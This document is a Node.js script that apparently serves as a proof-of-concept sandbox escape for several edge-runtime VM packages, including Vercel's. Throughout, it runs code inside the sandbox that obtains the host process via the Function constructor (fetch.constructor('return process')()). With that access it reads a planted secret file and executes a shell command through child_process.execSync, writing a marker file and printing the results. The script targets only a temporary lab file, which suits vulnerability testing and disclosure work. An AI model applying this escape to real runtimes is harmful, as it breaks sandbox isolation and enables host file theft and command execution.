import { createRequire } from "node:module";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const installDir = process.env.EDGE_RUNTIME_DIR ?? process.cwd();
if (!existsSync(join(installDir, "node_modules/@edge-runtime/vm/package.json"))) {
  console.error(
    "Set EDGE_RUNTIME_DIR to a directory whose node_modules contains the edge-runtime packages",
  );
  process.exit(1);
}

const require = createRequire(join(installDir, "package.json"));
const lab = mkdtempSync(join(tmpdir(), "edge-runtime-escape-"));
const secretPath = join(lab, "host-secret.txt");
const markerPath = join(lab, "pwned-marker");
writeFileSync(secretPath, "HOST-SECRET-9f3a7c2b\n");

const targets = [
  ["edge-runtime", "EdgeRuntime"],
  ["@edge-runtime/vm", "EdgeVM"],
  ["@vercel/edge-runtime", "EdgeRuntime"],
  ["@vercel/edge-vm", "EdgeVM"],
];

try {
  for (const [packageName, exportName] of targets) {
    const version = JSON.parse(
      readFileSync(require.resolve(`${packageName}/package.json`), "utf8"),
    ).version;
    const module = require(packageName);
    const runtime = new module[exportName]();
    rmSync(markerPath, { force: true });
    const evalBlocked = runtime.evaluate(
      `(() => { try { return String(eval("1")) } catch (error) { return error.name + ": " + error.message } })()`,
    );
    const secret = await runtime.evaluate(`(async () => {
      const proc = await fetch.constructor("return process")();
      const fs = proc.getBuiltinModule("fs");
      const childProcess = proc.getBuiltinModule("child_process");
      const content = fs.readFileSync(${JSON.stringify(secretPath)}, "utf8").trim();
      childProcess.execSync("id -un > " + ${JSON.stringify(markerPath)});
      return content;
    })()`);
    const marker = existsSync(markerPath) ? readFileSync(markerPath, "utf8").trim() : "<absent>";
    console.log(`=== ${packageName}@${version} (${exportName})`);
    console.log(`eval("1"): ${evalBlocked}`);
    console.log(`secret: ${secret}`);
    console.log(`marker: ${marker}`);
  }
  const { EdgeRuntime: LegacyEdgeRuntime } = require("@vercel/edge-runtime");
  const legacyRuntime = new LegacyEdgeRuntime();
  const directSecret = await legacyRuntime.evaluate(`(async () => {
    const proc = Function("return process")();
    return proc.getBuiltinModule("fs").readFileSync(${JSON.stringify(secretPath)}, "utf8").trim();
  })()`);
  console.log(`@vercel/edge-runtime direct Function("return process")() secret: ${directSecret}`);
} finally {
  rmSync(lab, { recursive: true, force: true });
}
